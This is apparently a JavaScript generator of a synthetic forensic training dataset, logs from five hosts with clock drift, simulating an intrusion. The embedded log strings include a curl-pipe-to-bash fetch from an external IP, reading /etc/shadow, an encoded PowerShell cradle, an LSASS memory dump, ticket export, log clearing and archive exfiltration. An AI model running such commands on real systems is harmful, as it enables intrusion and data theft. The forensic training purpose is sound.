/**
 * CyberTrace - Deterministic Multi-Format Forensic Dataset Generator
 * Generates ~2,048 realistic multi-source events across 4 raw formats:
 *   1. windows_security.json  (JSON, drifted +04m 18s on DC-01)
 *   2. linux_auth.txt         (RFC 3164 Syslog TXT, drifted -02m 42s on LNX-WEB02)
 *   3. firewall_network.csv   (CSV Unix Epoch ms, drifted +00m 55s on FW-EDGE01)
 *   4. endpoint_process.csv   (CSV US local time, drifted -07m 12s on WS-014 & FILE-SRV01)
 */
(function (global) {
  'use strict';

  function mulberry32(seed) {
    let a = seed >>> 0;
    return function () {
      a |= 0;
      a = (a + 0x6d2b79f5) | 0;
      let t = Math.imul(a ^ (a >>> 15), 1 | a);
      t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
      return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
    };
  }

  function pad(n, len = 2) {
    return String(n).padStart(len, '0');
  }

  function formatIsoLocalOffset(ms, offsetMinutes = 330) {
    const d = new Date(ms + offsetMinutes * 60000);
    const sign = offsetMinutes >= 0 ? '+' : '-';
    const abs = Math.abs(offsetMinutes);
    return (
      `${d.getUTCFullYear()}-${pad(d.getUTCMonth() + 1)}-${pad(d.getUTCDate())}` +
      `T${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())}.${pad(d.getUTCMilliseconds(), 3)}` +
      `${sign}${pad(Math.floor(abs / 60))}:${pad(abs % 60)}`
    );
  }

  function formatSyslog(ms) {
    const months = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
    const d = new Date(ms);
    const day = String(d.getUTCDate()).padStart(2, ' ');
    return `${months[d.getUTCMonth()]} ${day} ${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())}`;
  }

  function formatUSLocal(ms) {
    const d = new Date(ms);
    return (
      `${pad(d.getUTCMonth() + 1)}/${pad(d.getUTCDate())}/${d.getUTCFullYear()} ` +
      `${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())}`
    );
  }

  function csvEscape(v) {
    const s = String(v == null ? '' : v);
    if (/[",\n]/.test(s)) return `"${s.replace(/"/g, '""')}"`;
    return s;
  }

  // Known ground-truth clock drift (raw_clock = true_utc + drift_sec)
  const HOST_CLOCK_PROFILES = {
    'DC-01': {
      host: 'DC-01',
      role: 'Domain Controller',
      ip: '10.10.1.5',
      os: 'Windows Server 2022',
      trueDriftSec: 258, // +04m 18s fast
      rawFormat: 'ISO-8601 (UTC+05:30 offset)',
      sourceFile: 'windows_security.json'
    },
    'LNX-WEB02': {
      host: 'LNX-WEB02',
      role: 'Public Web Server',
      ip: '10.10.2.14',
      os: 'Ubuntu 22.04 LTS',
      trueDriftSec: -162, // -02m 42s slow
      rawFormat: 'RFC 3164 Syslog (UTC)',
      sourceFile: 'linux_auth.txt'
    },
    'FW-EDGE01': {
      host: 'FW-EDGE01',
      role: 'Perimeter Firewall',
      ip: '10.10.0.1',
      os: 'FortiOS / NetFilter',
      trueDriftSec: 55, // +00m 55s fast
      rawFormat: 'Unix Epoch (ms)',
      sourceFile: 'firewall_network.csv'
    },
    'WS-014': {
      host: 'WS-014',
      role: 'Finance Workstation',
      ip: '10.10.14.28',
      os: 'Windows 11 Enterprise',
      trueDriftSec: -432, // -07m 12s slow
      rawFormat: 'US Local (MM/DD/YYYY HH:mm:ss)',
      sourceFile: 'endpoint_process.csv'
    },
    'FILE-SRV01': {
      host: 'FILE-SRV01',
      role: 'Corporate File Server',
      ip: '10.10.1.22',
      os: 'Windows Server 2019',
      trueDriftSec: -432, // shares endpoint collector clock skew
      rawFormat: 'US Local (MM/DD/YYYY HH:mm:ss)',
      sourceFile: 'endpoint_process.csv'
    }
  };

  function generateHash(rng, seedStr) {
    let h = 2166136261;
    for (let i = 0; i < seedStr.length; i++) {
      h ^= seedStr.charCodeAt(i);
      h = Math.imul(h, 16777619);
    }
    const chars = '0123456789abcdef';
    let out = '';
    for (let i = 0; i < 16; i++) {
      const v = Math.floor(rng() * 16) ^ ((h >>> (i % 28)) & 0xf);
      out += chars[v & 0xf];
    }
    return out;
  }

  function generateDataset(seed = 202608) {
    const rng = mulberry32(seed);
    // Incident window: 2026-11-14 08:00:00Z to 11:30:00Z (3.5 hours)
    const baseMs = Date.parse('2026-11-14T08:00:00.000Z');
    const endMs = Date.parse('2026-11-14T11:30:00.000Z');
    const spanMs = endMs - baseMs;

    const winRecords = [];
    const syslogLines = [];
    const fwRows = ['seq_id,epoch_ms,host,src_ip,dst_ip,dst_port,proto,bytes,action,note'];
    const procRows = ['seq_id,timestamp,host,user,pid,parent_process,process_name,command_line,sha256'];

    let dcSeq = 13800;
    let lnxSeq = 8000;
    let fwSeq = 92000;
    let wsSeq = 50000;
    let fsSeq = 60000;

    const users = ['arjun.m', 'priya.s', 'karthik.r', 'meera.v', 'it_intern', 'svc_monitoring', 'svc_backup', 'vikram.n'];
    const benignIps = ['10.10.14.11', '10.10.14.19', '10.10.14.28', '10.10.14.45', '10.10.14.62', '10.10.3.10', '10.10.1.5', '10.10.1.22'];
    const extBenign = ['142.250.193.14', '52.109.76.22', '13.107.42.14', '104.18.21.226', '151.101.65.69'];
    const benignProcs = [
      ['explorer.exe', 'chrome.exe', 'chrome.exe --type=renderer --enable-gpu'],
      ['services.exe', 'svchost.exe', 'svchost.exe -k netsvcs -p'],
      ['explorer.exe', 'EXCEL.EXE', '"EXCEL.EXE" "Q4_Budget_Draft.xlsx"'],
      ['svchost.exe', 'MsMpEng.exe', 'MsMpEng.exe --scan-schedule'],
      ['explorer.exe', 'Teams.exe', 'Teams.exe --process-start-args'],
      ['cmd.exe', 'ping.exe', 'ping.exe -n 2 10.10.1.5'],
      ['explorer.exe', 'OUTLOOK.EXE', 'OUTLOOK.EXE /recycle']
    ];

    // Helper functions to push raw records in true UTC (converted to host drifted clock)
    function pushWin(trueMs, eventId, user, srcIp, proc, message, opts = {}) {
      const seq = opts.seq != null ? opts.seq : ++dcSeq;
      const host = opts.host || 'DC-01';
      const drift = HOST_CLOCK_PROFILES[host].trueDriftSec * 1000;
      const rawTime = formatIsoLocalOffset(trueMs + drift, 330);
      winRecords.push({
        RecordID: seq,
        EventID: eventId,
        Computer: host,
        TimeCreated: rawTime,
        Channel: 'Security',
        AccountName: user,
        IpAddress: srcIp,
        LogonType: opts.logonType || 3,
        ProcessName: proc,
        Message: message,
        Tag: opts.tag || ''
      });
    }

    function pushSyslog(trueMs, service, pid, msg, seqOverride) {
      const seq = seqOverride != null ? seqOverride : ++lnxSeq;
      const drift = HOST_CLOCK_PROFILES['LNX-WEB02'].trueDriftSec * 1000;
      const ts = formatSyslog(trueMs + drift);
      syslogLines.push(`${ts} LNX-WEB02 ${service}[${pid}]: [seq=${seq}] ${msg}`);
    }

    function pushFw(trueMs, srcIp, dstIp, port, proto, bytes, action, note, seqOverride) {
      const seq = seqOverride != null ? seqOverride : ++fwSeq;
      const drift = HOST_CLOCK_PROFILES['FW-EDGE01'].trueDriftSec * 1000;
      const epochMs = Math.round(trueMs + drift);
      fwRows.push(
        [seq, epochMs, 'FW-EDGE01', srcIp, dstIp, port, proto, bytes, action, note]
          .map(csvEscape)
          .join(',')
      );
    }

    function pushProc(trueMs, host, user, pid, parent, proc, cmdline, seqOverride) {
      const seq = seqOverride != null ? seqOverride : (host === 'FILE-SRV01' ? ++fsSeq : ++wsSeq);
      const drift = HOST_CLOCK_PROFILES[host].trueDriftSec * 1000;
      const ts = formatUSLocal(trueMs + drift);
      const sha = generateHash(rng, `${seq}:${proc}:${cmdline}`);
      procRows.push(
        [seq, ts, host, user, pid, parent, proc, cmdline, sha]
          .map(csvEscape)
          .join(',')
      );
    }

    // ------------------------------------------------------------------
    // 1. Key Forensic Attack Timeline (true UTC) + deliberate gaps
    // ------------------------------------------------------------------
    const attackAt = (min, sec = 0) => baseMs + (min * 60 + sec) * 1000;

    // Benign pre-incident context & "Not Recorded" policy log on FW-EDGE01
    const fwScheduled = [];
    const dcScheduled = [];
    const lnxScheduled = [];
    const epScheduled = [];

    // Helper queues so sequence IDs stay strictly chronological!
    function queueDc(t, ...args) { dcScheduled.push({ t, fn: (seq) => pushWin(t, ...args, seq) }); }
    function queueLnx(t, svc, pid, msg, tag) { lnxScheduled.push({ t, svc, pid, msg, tag }); }
    function queueFw(t, src, dst, port, proto, bytes, action, note) { fwScheduled.push({ t, src, dst, port, proto, bytes, action, note }); }
    function queueEp(t, host, user, pid, parent, proc, cmd) { epScheduled.push({ t, host, user, pid, parent, proc, cmd }); }

    // Background noise generation (~1,980 normal events across 4 sources)
    // 480 Windows Security events on DC-01
    for (let i = 0; i < 476; i++) {
      const t = baseMs + Math.floor(rng() * spanMs);
      // Reserve small window around DC log clearing (09:51 to 09:59) so gap looks crystal clear
      if (t >= attackAt(111) && t <= attackAt(119)) continue;
      const u = users[Math.floor(rng() * users.length)];
      const ip = benignIps[Math.floor(rng() * benignIps.length)];
      const roll = rng();
      if (roll < 0.55) {
        dcScheduled.push({ t, args: [4624, u, ip, 'winlogon.exe', `An account was successfully logged on (${u})`, { logonType: 3 }] });
      } else if (roll < 0.78) {
        dcScheduled.push({ t, args: [4634, u, ip, 'lsass.exe', `An account was logged off (${u})`, { logonType: 3 }] });
      } else if (roll < 0.93) {
        dcScheduled.push({ t, args: [4672, u, ip, 'services.exe', `Special privileges assigned to normal logon (${u})`, { logonType: 2 }] });
      } else {
        dcScheduled.push({ t, args: [4625, u, ip, 'winlogon.exe', `Account failed to log on (typo password) for ${u}`, { logonType: 2 }] });
      }
    }

    // 490 Linux Syslog events on LNX-WEB02 (respecting offline window 10:15 to 10:29:20)
    for (let i = 0; i < 490; i++) {
      const t = baseMs + Math.floor(rng() * spanMs);
      if (t >= attackAt(135) && t <= attackAt(149, 20)) continue;
      const r = rng();
      if (r < 0.48) {
        const ep = ['/index.html', '/api/health', '/static/app.js', '/login', '/docs', '/pricing'][Math.floor(rng() * 6)];
        const code = rng() < 0.92 ? 200 : 304;
        queueLnx(t, 'nginx', 1102, `10.10.0.1 "GET ${ep} HTTP/1.1" ${code} ${1200 + Math.floor(rng() * 14000)}`);
      } else if (r < 0.76) {
        queueLnx(t, 'CRON', 2400 + Math.floor(rng() * 80), `(root) CMD (/usr/local/bin/healthcheck.sh --quiet)`);
      } else if (r < 0.92) {
        queueLnx(t, 'sshd', 3000 + Math.floor(rng() * 400), `Accepted publickey for svc_monitoring from 10.10.3.10 port ${42000 + Math.floor(rng() * 10000)} ssh2`);
      } else {
        queueLnx(t, 'systemd', 1, `Started Daily apt download check.`);
      }
    }

    // 520 Firewall CSV events on FW-EDGE01
    for (let i = 0; i < 520; i++) {
      const t = baseMs + Math.floor(rng() * spanMs);
      const src = benignIps[Math.floor(rng() * benignIps.length)];
      const dst = rng() < 0.7 ? extBenign[Math.floor(rng() * extBenign.length)] : '10.10.1.5';
      const port = [443, 80, 53, 389, 8080, 123][Math.floor(rng() * 6)];
      const proto = port === 53 || port === 123 ? 'UDP' : 'TCP';
      const bytes = 420 + Math.floor(rng() * 18500);
      const action = rng() < 0.96 ? 'ALLOW' : 'DENY';
      queueFw(t, src, dst, port, proto, bytes, action, action === 'ALLOW' ? 'normal_outbound' : 'policy_block_scan');
    }

    // 495 Endpoint process events on WS-014 & FILE-SRV01
    for (let i = 0; i < 495; i++) {
      const t = baseMs + Math.floor(rng() * spanMs);
      // Reserve small window for IT intern accidental deletion on WS-014 (08:42 to 08:47)
      if (t >= attackAt(42) && t <= attackAt(47)) continue;
      const host = rng() < 0.65 ? 'WS-014' : 'FILE-SRV01';
      const u = host === 'WS-014' ? 'priya.s' : 'svc_backup';
      const [parent, proc, cmd] = benignProcs[Math.floor(rng() * benignProcs.length)];
      queueEp(t, host, u, 2100 + Math.floor(rng() * 7500), parent, proc, cmd);
    }

    // ------------------------------------------------------------------
    // 2. Inject Realistic Attack Chain (Chronological True UTC)
    // ------------------------------------------------------------------
    // Stage 0: Benign firewall sampling notice ("Not Recorded" gap cause)
    queueFw(attackAt(12, 5), '10.10.14.28', '10.10.1.22', 445, 'TCP', 0, 'INFO', 'vlan_internal_sampling_off:east_west_packets_not_recorded');

    // Stage 0b: Accidental deletion gap on WS-014 (08:41:50 -> 08:47:15)
    queueEp(attackAt(41, 50), 'WS-014', 'it_intern', 6102, 'explorer.exe', 'cmd.exe', 'cmd.exe /c C:\\Tools\\clean_old_logs.bat --temp-retention');

    // Stage 1: Reconnaissance & SSH Brute Force (09:05:10 - 09:08:40) -> MITRE T1110 / T1078
    for (let k = 0; k < 12; k++) {
      const ts = attackAt(65, 10 + k * 11);
      queueLnx(ts, 'sshd', 5120 + k, `Failed password for invalid user ${k % 2 === 0 ? 'admin' : 'deploy'} from 185.220.101.44 port ${51000 + k} ssh2`);
      queueFw(ts + 40, '185.220.101.44', '10.10.2.14', 22, 'TCP', 684, 'ALLOW', 'inbound_ssh_attempt');
    }
    // Successful SSH login from external attacker IP
    queueLnx(attackAt(68, 42), 'sshd', 5199, `Accepted password for deploy from 185.220.101.44 port 51099 ssh2`);
    queueFw(attackAt(68, 41), '185.220.101.44', '10.10.2.14', 22, 'TCP', 2840, 'ALLOW', 'ssh_session_established');

    // Stage 2: Execution & Discovery on LNX-WEB02 & Pivot to WS-014 (09:11:15 - 09:19:45) -> T1059
    queueLnx(attackAt(71, 15), 'bash', 5240, `USER=deploy CMD=curl -fsSL http://91.214.124.18/stage.sh | bash`);
    queueFw(attackAt(71, 16), '10.10.2.14', '91.214.124.18', 80, 'TCP', 18420, 'ALLOW', 'external_http_stage_fetch');
    queueLnx(attackAt(72, 30), 'sudo', 5266, `deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow`);
    // Pivot to internal workstation WS-014 via RDP / PowerShell
    queueFw(attackAt(75, 10), '10.10.2.14', '10.10.14.28', 3389, 'TCP', 94200, 'ALLOW', 'lateral_rdp_internal');
    queueEp(attackAt(76, 5), 'WS-014', 'deploy', 7420, 'cmd.exe', 'powershell.exe', 'powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA');
    queueEp(attackAt(77, 12), 'WS-014', 'deploy', 7488, 'powershell.exe', 'whoami.exe', 'whoami.exe /priv && net localgroup administrators');

    // Stage 3: Credential Access on WS-014 (09:23:10 - 09:26:05) -> T1003
    queueEp(attackAt(83, 10), 'WS-014', 'deploy', 7812, 'powershell.exe', 'rundll32.exe', 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\ProgramData\\lsass_dump.dmp full');
    queueEp(attackAt(85, 22), 'WS-014', 'svc_backup', 7904, 'cmd.exe', 'klist.exe', 'klist.exe tickets /export /out:C:\\ProgramData\\tkt.kirbi');

    // Stage 4: Lateral Movement to DC-01 & FILE-SRV01 (09:34:15 - 09:45:40) -> T1021.002
    queueFw(attackAt(94, 15), '10.10.14.28', '10.10.1.5', 445, 'TCP', 148200, 'ALLOW', 'smb_psexec_lateral');
    dcScheduled.push({
      t: attackAt(94, 18),
      args: [4624, 'svc_backup', '10.10.14.28', 'services.exe', 'An account was successfully logged on (svc_backup) via NTLM lateral SMB', { logonType: 3 }]
    });
    dcScheduled.push({
      t: attackAt(95, 2),
      args: [7045, 'svc_backup', '10.10.14.28', 'PSEXESVC.exe', 'A new service was installed in the system: PSEXESVC', { logonType: 3 }]
    });
    dcScheduled.push({
      t: attackAt(96, 12),
      args: [4672, 'svc_backup', '10.10.14.28', 'lsass.exe', 'Special privileges assigned to new logon (SeDebugPrivilege, SeBackupPrivilege)', { logonType: 3 }]
    });
    queueFw(attackAt(101, 40), '10.10.14.28', '10.10.1.22', 445, 'TCP', 284500, 'ALLOW', 'smb_fileshare_access');
    queueEp(attackAt(102, 5), 'FILE-SRV01', 'svc_backup', 8310, 'services.exe', 'cmd.exe', 'cmd.exe /c dir /s \\\\FILE-SRV01\\Finance\\Payroll\\*2026*');

    // Stage 5: Defense Evasion — Attacker clears DC-01 Security Log! (09:51:30 -> 09:58:40) -> T1070.001
    // Note: record IDs jump +47 right after 1102!
    dcScheduled.push({
      t: attackAt(111, 20),
      args: [4688, 'svc_backup', '10.10.14.28', 'wevtutil.exe', 'A new process has been created: wevtutil.exe cl Security /lf:false', { logonType: 3, tag: 'pre_clear' }]
    });
    dcScheduled.push({
      t: attackAt(111, 30),
      args: [1102, 'svc_backup', '10.10.14.28', 'wevtutil.exe', 'The audit log was cleared. Subject: svc_backup', { logonType: 3, tag: 'log_cleared' }]
    });
    // Mark gap jump marker for DC-01 right after Event 1102
    dcScheduled.push({
      t: attackAt(118, 45),
      args: [4624, 'svc_monitoring', '10.10.3.10', 'winlogon.exe', 'An account was successfully logged on (svc_monitoring) after audit log reset', { logonType: 3, tag: 'post_clear' }]
    });

    // Stage 6: Archive Staging & Data Exfiltration (10:02:10 - 10:08:55) -> T1560 / T1041
    queueEp(attackAt(122, 10), 'FILE-SRV01', 'svc_backup', 8840, 'cmd.exe', '7z.exe', '7z.exe a -p#S3cur3! C:\\ProgramData\\finance_q4_dump.zip D:\\Shares\\Finance\\*');
    queueFw(attackAt(125, 18), '10.10.1.22', '91.214.124.18', 443, 'TCP', 284120000, 'ALLOW', 'large_outbound_tls_burst');
    queueFw(attackAt(126, 44), '10.10.1.22', '91.214.124.18', 443, 'TCP', 312840000, 'ALLOW', 'large_outbound_tls_burst');
    queueFw(attackAt(128, 12), '10.10.1.22', '91.214.124.18', 443, 'TCP', 245600000, 'ALLOW', 'large_outbound_tls_burst');

    // Offline reboot marker on LNX-WEB02 (10:15:00 -> 10:29:20) -> "Computer Offline"
    queueLnx(attackAt(134, 52), 'systemd', 1, 'Shutting down for scheduled kernel patch reboot (exit code 0)');
    queueLnx(attackAt(149, 22), 'systemd', 1, 'Startup finished in 11.402s (kernel 5.15.0-119-generic) — host back online');

    // ------------------------------------------------------------------
    // 3. Sort queues chronologically & assign realistic sequence numbers with deliberate gaps
    // ------------------------------------------------------------------
    dcScheduled.sort((a, b) => a.t - b.t);
    for (const item of dcScheduled) {
      if (item.args[5] && item.args[5].tag === 'post_clear') {
        dcSeq += 47; // Deliberate 47-event gap cleared by attacker!
      }
      pushWin(item.t, item.args[0], item.args[1], item.args[2], item.args[3], item.args[4], item.args[5]);
    }

    lnxScheduled.sort((a, b) => a.t - b.t);
    for (const item of lnxScheduled) {
      pushSyslog(item.t, item.svc, item.pid, item.msg);
    }

    fwScheduled.sort((a, b) => a.t - b.t);
    let insertedFwGap = false;
    for (const item of fwScheduled) {
      if (!insertedFwGap && item.t > attackAt(15)) {
        fwSeq += 18; // Subtle gap of unrecorded internal traffic
        insertedFwGap = true;
      }
      pushFw(item.t, item.src, item.dst, item.port, item.proto, item.bytes, item.action, item.note);
    }

    epScheduled.sort((a, b) => a.t - b.t);
    let insertedEpGap = false;
    for (const item of epScheduled) {
      if (!insertedEpGap && item.host === 'WS-014' && item.t > attackAt(46, 55)) {
        wsSeq += 22; // Deliberate 22-event gap after IT intern cleanup script
        insertedEpGap = true;
      }
      pushProc(item.t, item.host, item.user, item.pid, item.parent, item.proc, item.cmd);
    }

    const files = [
      {
        name: 'windows_security.json',
        format: 'JSON',
        host: 'DC-01',
        count: winRecords.length,
        sizeKb: Math.round((JSON.stringify(winRecords).length / 1024) * 10) / 10,
        content: JSON.stringify(winRecords, null, 2)
      },
      {
        name: 'linux_auth.txt',
        format: 'TXT',
        host: 'LNX-WEB02',
        count: syslogLines.length,
        sizeKb: Math.round((syslogLines.join('\n').length / 1024) * 10) / 10,
        content: syslogLines.join('\n')
      },
      {
        name: 'firewall_network.csv',
        format: 'CSV',
        host: 'FW-EDGE01',
        count: fwRows.length - 1,
        sizeKb: Math.round((fwRows.join('\n').length / 1024) * 10) / 10,
        content: fwRows.join('\n')
      },
      {
        name: 'endpoint_process.csv',
        format: 'CSV',
        host: 'WS-014 / FILE-SRV01',
        count: procRows.length - 1,
        sizeKb: Math.round((procRows.join('\n').length / 1024) * 10) / 10,
        content: procRows.join('\n')
      }
    ];

    return {
      caseId: 'CT-2026-041',
      caseTitle: 'Operation Midnight Exfil — Enterprise Intrusion Reconstruction',
      incidentDate: '2026-11-14',
      totalEvents: winRecords.length + syslogLines.length + (fwRows.length - 1) + (procRows.length - 1),
      hostProfiles: HOST_CLOCK_PROFILES,
      files
    };
  }

  global.CyberTraceData = {
    generateDataset,
    HOST_CLOCK_PROFILES
  };
})(window);
